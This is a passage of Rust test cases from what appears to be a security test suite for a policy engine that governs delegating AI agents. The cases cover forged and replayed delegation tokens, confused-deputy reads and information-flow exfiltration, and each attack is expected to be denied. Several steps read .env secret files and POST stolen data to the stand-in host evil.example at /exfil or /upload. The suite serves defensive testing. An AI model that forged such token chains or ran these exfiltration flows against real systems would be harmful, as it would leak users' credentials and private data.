        let _ = svc.close_task("task-d6-1")?;
    }
    // Step 1: replay closed task token
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        true,
        ACTION_FS_READ,
        "agent-b",
        "group-g",
        false,
        fs_read_ev(
            "agent-b",
            &g_b,
            KIND_REQUEST,
            "d6-1",
            "~/proj/readme.md",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d6-1",
            "~/proj/readme.md",
            "read_content",
        )),
        env_with_tok(child_tok.as_deref(), Some("task-d6-1")).as_ref(),
        "deny",
        &["DELEGATION_REVOKED", "403 DELEGATION_REVOKED"],
        2,
        "replay revoked token after close_task",
    )?);
    Ok(rows)
}

fn case_d7(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let cyc_tok = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d7",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**"],
        4,
        2,
        6,
        true,
        false,
        &[],
    )? {
        let hop_ab = DelegationToken::decode(&tok_a_raw)?.attenuate(DelegationCaveat {
            to_agent: "agent-b".to_owned(),
            to_group: "group-g".to_owned(),
            scopes: vec!["fs:read:path=~/proj/**".to_owned()],
            expires_at_ns: exp,
            redelegate: true,
            cross_group_allowed: false,
        })?;
        let cyc = forge_chain_append(
            &hop_ab,
            DelegationCaveat {
                to_agent: "agent-a".to_owned(),
                to_group: "group-g".to_owned(),
                scopes: vec!["fs:read:path=~/proj/readme.md".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            },
        )?;
        Some(cyc.encode()?)
    } else {
        None
    };
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    Ok(vec![ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_READ,
        "agent-a",
        "group-g",
        false,
        fs_read_ev(
            "agent-a",
            &g_a,
            KIND_REQUEST,
            "d7-0",
            "~/proj/readme.md",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-a",
            &g_a,
            KIND_RESPONSE,
            "d7-0",
            "~/proj/readme.md",
            "read_content",
        )),
        env_with_tok(cyc_tok.as_deref(), Some("task-d7")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        2,
        "A-T3 cycle A -> B -> A rejected",
    )?])
}

fn case_d8(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let toks = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d8",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**"],
        3,
        2,
        3,
        true,
        false,
        &[],
    )? {
        let tok_a = DelegationToken::decode(&tok_a_raw)?;
        let mk = |parent: &DelegationToken, to: &str, red: bool| -> AnyResult<DelegationToken> {
            Ok(parent.attenuate(DelegationCaveat {
                to_agent: to.to_owned(),
                to_group: "group-g".to_owned(),
                scopes: vec!["fs:read:path=~/proj/readme.md".to_owned()],
                expires_at_ns: exp,
                redelegate: red,
                cross_group_allowed: false,
            })?)
        };
        let b1 = mk(&tok_a, "agent-b1", true)?;
        let b2 = mk(&tok_a, "agent-b2", true)?;
        let b3 = mk(&tok_a, "agent-b3", false)?;
        let c1 = mk(&b1, "agent-c1", false)?;
        let c2 = mk(&b2, "agent-c2", false)?;
        Some([
            b1.encode()?,
            b2.encode()?,
            b3.encode()?,
            c1.encode()?,
            c2.encode()?,
        ])
    } else {
        None
    };
    let steps = [
        ("agent-b1", false, "allow", &["fs_read"][..], "fanout 1/2"),
        ("agent-b2", false, "allow", &["fs_read"][..], "fanout 2/2"),
        (
            "agent-b3",
            true,
            "deny",
            &[
                "DELEGATION_FANOUT_EXCEEDED",
                "429 DELEGATION_FANOUT_EXCEEDED",
            ][..],
            "exceeds per-parent max_fanout=2",
        ),
        ("agent-c1", false, "allow", &["fs_read"][..], "total 3/3"),
        (
            "agent-c2",
            true,
            "deny",
            &[
                "DELEGATION_FANOUT_EXCEEDED",
                "429 DELEGATION_FANOUT_EXCEEDED",
            ][..],
            "exceeds per-task max_total=3",
        ),
    ];
    for (idx, (agent, is_atk, exp_dec, exp_rules, note)) in steps.into_iter().enumerate() {
        let tok = toks.as_ref().map(|arr| arr[idx].as_str());
        let g = ctx.baseline.eff_group(agent, "group-g");
        let rid = format!("d8-{idx}");
        let row = ctx.decide_exec_step(
            &svc,
            idx,
            is_atk,
            ACTION_FS_READ,
            agent,
            "group-g",
            false,
            fs_read_ev(
                agent,
                &g,
                KIND_REQUEST,
                &rid,
                "~/proj/readme.md",
                "read_content",
            ),
            Some(fs_read_ev(
                agent,
                &g,
                KIND_RESPONSE,
                &rid,
                "~/proj/readme.md",
                "read_content",
            )),
            env_with_tok(tok, Some("task-d8")).as_ref(),
            exp_dec,
            exp_rules,
            6,
            note,
        )?;
        rows.push(row);
    }
    Ok(rows)
}

fn case_d9(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let (wider_path, wider_act) = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d9",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/sub/**"],
        2,
        4,
        8,
        true,
        false,
        &[],
    )? {
        let tok_a = DelegationToken::decode(&tok_a_raw)?;
        let wp = forge_chain_append(
            &tok_a,
            DelegationCaveat {
                to_agent: "agent-b".to_owned(),
                to_group: "group-g".to_owned(),
                scopes: vec!["fs:read:path=~/proj/**".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            },
        )?
        .encode()?;
        let wa = forge_chain_append(
            &tok_a,
            DelegationCaveat {
                to_agent: "agent-b".to_owned(),
                to_group: "group-g".to_owned(),
                scopes: vec!["shell:exec".to_owned()],
                expires_at_ns: exp,
                redelegate: false,
                cross_group_allowed: false,
            },
        )?
        .encode()?;
        (Some(wp), Some(wa))
    } else {
        (None, None)
    };
    let g_b = ctx.baseline.eff_group("agent-b", "group-g");
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_READ,
        "agent-b",
        "group-g",
        false,
        fs_read_ev(
            "agent-b",
            &g_b,
            KIND_REQUEST,
            "d9-0",
            "~/proj/sub/ok.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d9-0",
            "~/proj/sub/ok.txt",
            "read_content",
        )),
        env_with_tok(wider_path.as_deref(), Some("task-d9")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        2,
        "A-T6 offline widened path caveat rejected",
    )?);
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        true,
        ACTION_SHELL_EXEC,
        "agent-b",
        "group-g",
        false,
        shell_exec_ev("agent-b", &g_b, KIND_REQUEST, "d9-1", "echo widen"),
        Some(shell_exec_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d9-1",
            "echo widen",
        )),
        env_with_tok(wider_act.as_deref(), Some("task-d9")).as_ref(),
        "deny",
        &["DELEGATION_INVALID", "403 DELEGATION_INVALID"],
        2,
        "A-T6 offline widened action caveat rejected",
    )?);
    Ok(rows)
}

fn case_d10(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let g_a1 = ctx.baseline.eff_group("agent-a1", "group-g");
    let g_a2 = ctx.baseline.eff_group("agent-a2", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");

    // Part A: upstream agent-a1 triggers @risk("high") rule twice -> risk >= 2 -> B's earlier token denied
    let tok_b1 = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d10-risk",
        "agent-a1",
        "group-g",
        &["fs:delete", "fs:read:path=~/proj/**"],
        2,
        2,
        4,
        true,
        true,
        &[],
    )? {
        Some(
            DelegationToken::decode(&tok_a_raw)?
                .attenuate(DelegationCaveat {
                    to_agent: "agent-b".to_owned(),
                    to_group: "group-h".to_owned(),
                    scopes: vec!["fs:delete".to_owned()],
                    expires_at_ns: exp,
                    redelegate: false,
                    cross_group_allowed: false,
                })?
                .encode()?,
        )
    } else {
        None
    };
    for i in 0..2 {
        let bound = NodeIdentity::new("agent-a1", &g_a1);
        let _ = svc.decide_with_envelope(
            fs_read_ev(
                "agent-a1",
                &g_a1,
                KIND_REQUEST,
                &format!("d10-probe-{i}"),
                "~/proj/forbidden_probe.txt",
                "read_content",
            ),
            None,
            Some(&bound),
        );
    }
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_DELETE,
        "agent-b",
        "group-h",
        false,
        fs_delete_ev("agent-b", &g_b, KIND_REQUEST, "d10-0", "~/proj/temp1.txt"),
        Some(fs_delete_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d10-0",
            "~/proj/temp1.txt",
        )),
        env_with_tok(tok_b1.as_deref(), Some("task-d10-risk")).as_ref(),
        "deny",
        &["delegation_risky_chain", "delegation_enforcement"],
        3,
        "A-T5 upstream @risk rule folds into downstream token",
    )?);

    // Part B: upstream agent-a2 acquires untrusted:web -> B's earlier token denied on fs:delete
    let tok_b2 = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-bob",
        "task-d10-web",
        "agent-a2",
        "group-g",
        &["fs:delete", "http:request:host=untrusted.example"],
        2,
        2,
        4,
        true,
        true,
        &[],
    )? {
        Some(
            DelegationToken::decode(&tok_a_raw)?
                .attenuate(DelegationCaveat {
                    to_agent: "agent-b".to_owned(),
                    to_group: "group-h".to_owned(),
                    scopes: vec!["fs:delete".to_owned()],
                    expires_at_ns: exp,
                    redelegate: false,
                    cross_group_allowed: false,
                })?
                .encode()?,
        )
    } else {
        None
    };
    let bound_a2 = NodeIdentity::new("agent-a2", &g_a2);
    if let Ok(r) = svc.decide_with_envelope(
        http_ev(
            "agent-a2",
            &g_a2,
            KIND_REQUEST,
            "d10-web",
            "untrusted.example",
            443,
            "GET",
            "/p",
        ),
        None,
        Some(&bound_a2),
    ) && r.decision == DecisionKind::Allow
    {
        let _ = svc.record_with_envelope(
            http_ev(
                "agent-a2",
                &g_a2,
                KIND_RESPONSE,
                "d10-web",
                "untrusted.example",
                443,
                "GET",
                "/p",
            ),
            None,
            Some(&bound_a2),
        );
    }
    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        true,
        ACTION_FS_DELETE,
        "agent-b",
        "group-h",
        false,
        fs_delete_ev("agent-b", &g_b, KIND_REQUEST, "d10-1", "~/proj/temp2.txt"),
        Some(fs_delete_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d10-1",
            "~/proj/temp2.txt",
        )),
        env_with_tok(tok_b2.as_deref(), Some("task-d10-web")).as_ref(),
        "deny",
        &["delegation_risky_chain", "delegation_enforcement"],
        3,
        "A-T5 upstream untrusted:web integrity defect folds into downstream token",
    )?);
    Ok(rows)
}

async fn case_d11(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let tok_b = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-alice",
        "task-d11",
        "agent-a",
        "group-no-egress",
        &["http:request"],
        2,
        2,
        4,
        true,
        true,
        &[],
    )? {
        Some(
            DelegationToken::decode(&tok_a_raw)?
                .attenuate(DelegationCaveat {
                    to_agent: "agent-b".to_owned(),
                    to_group: "group-h".to_owned(),
                    scopes: vec!["http:request".to_owned()],
                    expires_at_ns: exp,
                    redelegate: false,
                    cross_group_allowed: false,
                })?
                .encode()?,
        )
    } else {
        None
    };
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");
    Ok(vec![
        ctx.decide_http_probe_step(
            &svc,
            0,
            true,
            ACTION_HTTP_REQUEST,
            "agent-b",
            "group-h",
            false,
            http_ev(
                "agent-b",
                &g_b,
                KIND_REQUEST,
                "d11-0",
                "public.example",
                443,
                "POST",
                "/launder",
            ),
            Some(http_ev(
                "agent-b",
                &g_b,
                KIND_RESPONSE,
                "d11-0",
                "public.example",
                443,
                "POST",
                "/launder",
            )),
            env_with_tok(tok_b.as_deref(), Some("task-d11")).as_ref(),
            "deny",
            &["delegation_enforcement"],
            2,
            "A-T4 cross-group laundering blocked by Cedar_nt upstream re-evaluation",
        )
        .await?,
    ])
}

async fn case_d12(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let mut rows = Vec::new();
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");
    let g_high = ctx.baseline.eff_group("agent-high", "group-h");
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");

    // Part A: low-clearance origin delegates to B to read ~/proj/pii/users.csv -> denied by origin clearance
    let tok_low_b = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
        ctx,
        &svc,
        "user-low",
        "task-d12-low",
        "agent-a",
        "group-g",
        &["fs:read:path=~/proj/**"],
        2,
        2,
        4,
        true,
        true,
        &["public"],
    )? {
        Some(
            DelegationToken::decode(&tok_a_raw)?
                .attenuate(DelegationCaveat {
                    to_agent: "agent-b".to_owned(),
                    to_group: "group-h".to_owned(),
                    scopes: vec!["fs:read:path=~/proj/pii/users.csv".to_owned()],
                    expires_at_ns: exp,
                    redelegate: false,
                    cross_group_allowed: false,
                })?
                .encode()?,
        )
    } else {
        None
    };
    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        true,
        ACTION_FS_READ,
        "agent-b",
        "group-h",
        false,
        fs_read_ev(
            "agent-b",
            &g_b,
            KIND_REQUEST,
            "d12-0",
            "~/proj/pii/users.csv",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d12-0",
            "~/proj/pii/users.csv",
            "read_content",
        )),
        env_with_tok(tok_low_b.as_deref(), Some("task-d12-low")).as_ref(),
        "deny",
        &["delegation_enforcement"],
        3,
        "A-T7 read-direction confused deputy blocked by origin clearance",
    )?);

    // Part B: authorized high-clearance delegate reads PII and returns via message to agent-a -> IFC blocks A exfil
    let tok_high = issue_root_if_sec(
        ctx,
        &svc,
        "user-sec-admin",
        "task-d12-ret",
        "agent-high",
        "group-h",
        &["fs:read:path=~/proj/pii/*", "agent:message"],
        1,
        1,
        2,
        false,
        false,
        &["secret:pii:*"],
    )?
    .map(|(t, _)| t);
    let env_high = env_with_tok(tok_high.as_deref(), Some("task-d12-ret"));

    rows.push(ctx.decide_exec_step(
        &svc,
        1,
        false,
        ACTION_FS_READ,
        "agent-high",
        "group-h",
        false,
        fs_read_ev(
            "agent-high",
            &g_high,
            KIND_REQUEST,
            "d12-1",
            "~/proj/pii/users.csv",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-high",
            &g_high,
            KIND_RESPONSE,
            "d12-1",
            "~/proj/pii/users.csv",
            "read_content",
        )),
        env_high.as_ref(),
        "allow",
        &["fs_read"],
        3,
        "high-clearance delegate reads secret:pii",
    )?);
    rows.push(ctx.decide_protocol_step(
        &svc,
        2,
        false,
        ACTION_AGENT_MESSAGE,
        "agent-high",
        "group-h",
        false,
        message_ev(
            "agent-high",
            &g_high,
            "agent-a",
            &g_a,
            "task-d12-ret",
            "msg-d12",
            None,
            KIND_REQUEST,
            "d12-2",
        ),
        Some(message_ev(
            "agent-high",
            &g_high,
            "agent-a",
            &g_a,
            "task-d12-ret",
            "msg-d12",
            None,
            KIND_RESPONSE,
            "d12-2",
        )),
        env_high.as_ref(),
        "allow",
        &["agent_message"],
        3,
        "high-clearance delegate returns result to agent-a",
    ));
    rows.push(
        ctx.decide_http_probe_step(
            &svc,
            3,
            true,
            ACTION_HTTP_REQUEST,
            "agent-a",
            "group-g",
            false,
            http_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "d12-3",
                "evil.example",
                443,
                "POST",
                "/exfil",
            ),
            Some(http_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "d12-3",
                "evil.example",
                443,
                "POST",
                "/exfil",
            )),
            None,
            "deny",
            &[
                "ifc_sink_flow_control",
                "ifc_flow_control",
                "delegation_out_of_scope",
                "delegation_enforcement",
            ],
            3,
            "return flow taints agent-a and blocks public exfiltration",
        )
        .await?,
    );
    Ok(rows)
}

async fn case_d13(ctx: CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let dir = tempfile::tempdir()?;
    let db_path = dir.path().join("d13.redb");
    let ret = RetentionConfig {
        retention_ns: NANOS_PER_SEC,
        ..RetentionConfig::default()
    };
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");

    let child_tok = {
        let svc = ctx.open_pdp(Some(db_path.clone()), ctx.base_ifc.clone(), ret, true, None)?;
        let tok = if let Some((tok_a_raw, exp)) = issue_root_if_sec(
            &ctx,
            &svc,
            "user-alice",
            "task-d13",
            "agent-a",
            "group-g",
            &["fs:read:path=~/proj/**"],
            2,
            2,
            4,
            true,
            true,
            &[],
        )? {
            let c = DelegationToken::decode(&tok_a_raw)?
                .attenuate(DelegationCaveat {
                    to_agent: "agent-b".to_owned(),
                    to_group: "group-h".to_owned(),
                    scopes: vec!["fs:read:path=~/proj/readme.md".to_owned()],
                    expires_at_ns: exp,
                    redelegate: false,
                    cross_group_allowed: false,
                })?
                .encode()?;
            let _ = svc.close_task("task-d13")?;
            Some(c)
        } else {
            None
        };
        // Emit one event so restart exercises real retention pruning.
        let bound = NodeIdentity::new("agent-a", &g_a);
        let _ = svc.decide_with_envelope(
            fs_read_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "d13-seed",
                "~/proj/public.txt",
                "read_content",
            ),
            None,
            Some(&bound),
        );
        tok
    };

    tokio::time::sleep(Duration::from_millis(1_250)).await;

    let svc2 = ctx.open_pdp(Some(db_path), ctx.base_ifc.clone(), ret, true, None)?;
    Ok(vec![ctx.decide_exec_step(
        &svc2,
        0,
        true,
        ACTION_FS_READ,
        "agent-b",
        "group-h",
        false,
        fs_read_ev(
            "agent-b",
            &g_b,
            KIND_REQUEST,
            "d13-0",
            "~/proj/readme.md",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "d13-0",
            "~/proj/readme.md",
            "read_content",
        )),
        env_with_tok(child_tok.as_deref(), Some("task-d13")).as_ref(),
        "deny",
        &["DELEGATION_REVOKED", "403 DELEGATION_REVOKED"],
        2,
        "revoked token remains rejected after 1s retention prune and restart",
    )?])
}

async fn case_d14(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-g");
    Ok(vec![
        ctx.decide_exec_step(
            &svc,
            0,
            false,
            ACTION_FS_READ,
            "agent-a",
            "group-g",
            false,
            fs_read_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "d14-0",
                "~/proj/public.txt",
                "read_content",
            ),
            Some(fs_read_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "d14-0",
                "~/proj/public.txt",
                "read_content",
            )),
            None,
            "allow",
            &["fs_read"],
            2,
            "benign direct fs:read regression control",
        )?,
        ctx.decide_exec_step(
            &svc,
            1,
            false,
            ACTION_SHELL_EXEC,
            "agent-a",
            "group-g",
            false,
            shell_exec_ev("agent-a", &g_a, KIND_REQUEST, "d14-1", "echo benign"),
            Some(shell_exec_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "d14-1",
                "echo benign",
            )),
            None,
            "allow",
            &["shell_exec"],
            2,
            "benign direct shell:exec regression control",
        )?,
        ctx.decide_http_probe_step(
            &svc,
            2,
            false,
            ACTION_HTTP_REQUEST,
            "agent-b",
            "group-g",
            false,
            http_ev(
                "agent-b",
                &g_b,
                KIND_REQUEST,
                "d14-2",
                "public.example",
                443,
                "POST",
                "/ok",
            ),
            Some(http_ev(
                "agent-b",
                &g_b,
                KIND_RESPONSE,
                "d14-2",
                "public.example",
                443,
                "POST",
                "/ok",
            )),
            None,
            "allow",
            &["http_request"],
            2,
            "benign direct http:request regression control",
        )
        .await?,
    ])
}

// ---------------------------------------------------------------------------
// Family 2: IFC Core (I1 - I4)
// ---------------------------------------------------------------------------

async fn case_i1(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");
    Ok(vec![
        ctx.decide_exec_step(
            &svc,
            0,
            false,
            ACTION_FS_READ,
            "agent-a",
            "group-g",
            false,
            fs_read_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "i1-0",
                "~/proj/.env",
                "read_content",
            ),
            Some(fs_read_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "i1-0",
                "~/proj/.env",
                "read_content",
            )),
            None,
            "allow",
            &["fs_read"],
            2,
            "agent-a reads .env",
        )?,
        ctx.decide_protocol_step(
            &svc,
            1,
            false,
            ACTION_AGENT_HANDOFF,
            "agent-a",
            "group-g",
            false,
            handoff_ev(
                "agent-a",
                &g_a,
                "agent-b",
                &g_b,
                "default",
                KIND_REQUEST,
                "i1-1",
            ),
            Some(handoff_ev(
                "agent-a",
                &g_a,
                "agent-b",
                &g_b,
                "default",
                KIND_RESPONSE,
                "i1-1",
            )),
            None,
            "allow",
            &["agent_handoff"],
            2,
            "cross-group handoff A -> B",
        ),
        ctx.decide_http_probe_step(
            &svc,
            2,
            true,
            ACTION_HTTP_REQUEST,
            "agent-b",
            "group-h",
            false,
            http_ev(
                "agent-b",
                &g_b,
                KIND_REQUEST,
                "i1-2",
                "evil.example",
                443,
                "POST",
                "/exfil",
            ),
            Some(http_ev(
                "agent-b",
                &g_b,
                KIND_RESPONSE,
                "i1-2",
                "evil.example",
                443,
                "POST",
                "/exfil",
            )),
            None,
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            2,
            "cross-group exfiltration after handoff",
        )
        .await?,
    ])
}

async fn case_i2(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let (_tmp_home, home) = make_temp_home()?;
    let env_path = write_proj_file(&home, ".env", "I2_SECRET=stage-relay\n")?;
    let stage_path = home.join("proj").join("stage.txt");
    let upstream = UpstreamHttp::start().await?;
    let svc = ctx.open_mem_pdp()?;
    let srv = ObservedServer::start(svc, AuthConfig::default()).await?;

    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-g");
    let node_a = DistributedBoxNode::new(make_node_config(
        &srv.url, "agent-a", &g_a, &home, None, None,
    ))?;
    let node_b = DistributedBoxNode::new(make_node_config(
        &srv.url,
        "agent-b",
        &g_b,
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
        None,
    ))?;

    let mut rows = Vec::new();
    rows.push(
        shell_observed_step(
            ctx,
            &srv,
            &node_a,
            0,
            ACTION_FS_READ,
            "agent-a",
            "group-g",
            &format!("cat '{}'", env_path.display()),
            &["fs_read"],
            2,
            "real shell cat ~/proj/.env",
            |stdout, status| status == 0 && stdout.contains("I2_SECRET=stage-relay"),
        )
        .await?,
    );

    rows.push(
        shell_observed_step(
            ctx,
            &srv,
            &node_a,
            1,
            ACTION_FS_WRITE,
            "agent-a",
            "group-g",
            &format!("echo 'staged-secret' > '{}'", stage_path.display()),
            &["fs_write"],
            2,
            "real shell write ~/proj/stage.txt",
            |_, _| stage_path.exists(),
        )
        .await?,
    );

    rows.push(
        shell_observed_step(
            ctx,
            &srv,
            &node_b,
            2,
            ACTION_FS_READ,
            "agent-b",
            "group-g",
            &format!("cat '{}'", stage_path.display()),
            &["fs_read"],
            2,
            "real shell agent-b reads ~/proj/stage.txt",
            |stdout, status| status == 0 && stdout.contains("staged-secret"),
        )
        .await?,
    );

    let evil_url = format!("http://evil.example:{}/upload", upstream.addr.port());
    rows.push(
        mitm_http_step(
            ctx,
            &srv,
            &upstream,
            &node_b,
            3,
            true,
            "agent-b",
            "group-g",
            false,
            "POST",
            &evil_url,
            "stolen-stage",
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            2,
            "shared-file relay exfiltration via real MITM",
        )
        .await?,
    );

    node_a.shutdown().await;
    node_b.shutdown().await;
    srv.stop().await;
    upstream.stop().await;
    Ok(rows)
}

async fn case_i3(ctx: CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let dir = tempfile::tempdir()?;
    let db_path = dir.path().join("i3.redb");
    let ret = RetentionConfig {
        retention_ns: NANOS_PER_SEC,
        ..RetentionConfig::default()
    };
    let svc = ctx.open_pdp(Some(db_path), ctx.base_ifc.clone(), ret, true, None)?;
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-g");
    let mut rows = Vec::new();

    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        false,
        ACTION_FS_READ,
        "agent-a",
        "group-g",
        false,
        fs_read_ev(
            "agent-a",
            &g_a,
            KIND_REQUEST,
            "i3-0",
            "~/proj/.env",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-a",
            &g_a,
            KIND_RESPONSE,
            "i3-0",
            "~/proj/.env",
            "read_content",
        )),
        None,
        "allow",
        &["fs_read"],
        2,
        "agent-a reads .env before delay",
    )?);

    // Sleep past 1s temporal window & 1s retention
    tokio::time::sleep(Duration::from_millis(1_250)).await;

    rows.push(ctx.decide_protocol_step(
        &svc,
        1,
        false,
        ACTION_AGENT_HANDOFF,
        "agent-a",
        "group-g",
        false,
        handoff_ev(
            "agent-a",
            &g_a,
            "agent-b",
            &g_b,
            "default",
            KIND_REQUEST,
            "i3-1",
        ),
        Some(handoff_ev(
            "agent-a",
            &g_a,
            "agent-b",
            &g_b,
            "default",
            KIND_RESPONSE,
            "i3-1",
        )),
        None,
        "allow",
        &["agent_handoff"],
        2,
        "delayed handoff after 1s window expiry",
    ));
    rows.push(
        ctx.decide_http_probe_step(
            &svc,
            2,
            true,
            ACTION_HTTP_REQUEST,
            "agent-b",
            "group-g",
            false,
            http_ev(
                "agent-b",
                &g_b,
                KIND_REQUEST,
                "i3-2",
                "evil.example",
                443,
                "POST",
                "/slow-exfil",
            ),
            Some(http_ev(
                "agent-b",
                &g_b,
                KIND_RESPONSE,
                "i3-2",
                "evil.example",
                443,
                "POST",
                "/slow-exfil",
            )),
            None,
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            2,
            "delayed exfiltration beyond temporal window",
        )
        .await?,
    );
    Ok(rows)
}

async fn case_i4(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let (_tmp_home, home) = make_temp_home()?;
    let env_path = write_proj_file(&home, ".env", "I4_SECRET=sibling-test\n")?;
    let upstream = UpstreamHttp::start().await?;
    let svc = ctx.open_mem_pdp()?;
    let srv = ObservedServer::start(svc, AuthConfig::default()).await?;

    let g_a = ctx.baseline.eff_group("agent-a", "group-core");
    let g_b = ctx.baseline.eff_group("agent-b", "group-core");
    let g_c = ctx.baseline.eff_group("agent-c", "group-core");

    let node_a = DistributedBoxNode::new(make_node_config(
        &srv.url, "agent-a", &g_a, &home, None, None,
    ))?;
    let node_b = DistributedBoxNode::new(make_node_config(
        &srv.url,
        "agent-b",
        &g_b,
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
        None,
    ))?;
    let node_c = DistributedBoxNode::new(make_node_config(
        &srv.url,
        "agent-c",
        &g_c,
        &home,
        Some(mitm_config_for_hosts(&["public.example"])),
        None,
    ))?;

    let mut rows = Vec::new();
    rows.push(
        shell_observed_step(
            ctx,
            &srv,
            &node_a,
            0,
            ACTION_FS_READ,
            "agent-a",
            "group-core",
            &format!("cat '{}'", env_path.display()),
            &["fs_read"],
            3,
            "agent-a reads .env in group-core",
            |stdout, status| status == 0 && stdout.contains("I4_SECRET=sibling-test"),
        )
        .await?,
    );

    rows.push(ctx.decide_protocol_step(
        &srv.service,
        1,
        false,
        ACTION_AGENT_HANDOFF,
        "agent-a",
        "group-core",
        false,
        handoff_ev(
            "agent-a",
            &g_a,
            "agent-b",
            &g_b,
            "default",
            KIND_REQUEST,
            "i4-1",
        ),
        Some(handoff_ev(
            "agent-a",
            &g_a,
            "agent-b",
            &g_b,
            "default",
            KIND_RESPONSE,
            "i4-1",
        )),
        None,
        "allow",
        &["agent_handoff"],
        3,
        "agent-a hands off to agent-b in same group-core",
    ));

    let evil_url = format!("http://evil.example:{}/upload", upstream.addr.port());
    rows.push(
        mitm_http_step(
            ctx,
            &srv,
            &upstream,
            &node_b,
            2,
            true,
            "agent-b",
            "group-core",
            false,
            "POST",
            &evil_url,
            "exfil-from-b",
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            3,
            "tainted agent-b blocked on evil.example",
        )
        .await?,
    );

    // Clean sibling C in SAME group-core with zero causal edge from A/B!
    let pub_url = format!("http://public.example:{}/upload", upstream.addr.port());
    rows.push(
        mitm_http_step(
            ctx,
            &srv,
            &upstream,
            &node_c,
            3,
            false,
            "agent-c",
            "group-core",
            true,
            "POST",
            &pub_url,
            "public-report-from-c",
            "allow",
            &["http_request"],
            3,
            "clean sibling C in same group-core",
        )
        .await?,
    );

    node_a.shutdown().await;
    node_b.shutdown().await;
    node_c.shutdown().await;
    srv.stop().await;
    upstream.stop().await;
    Ok(rows)
}

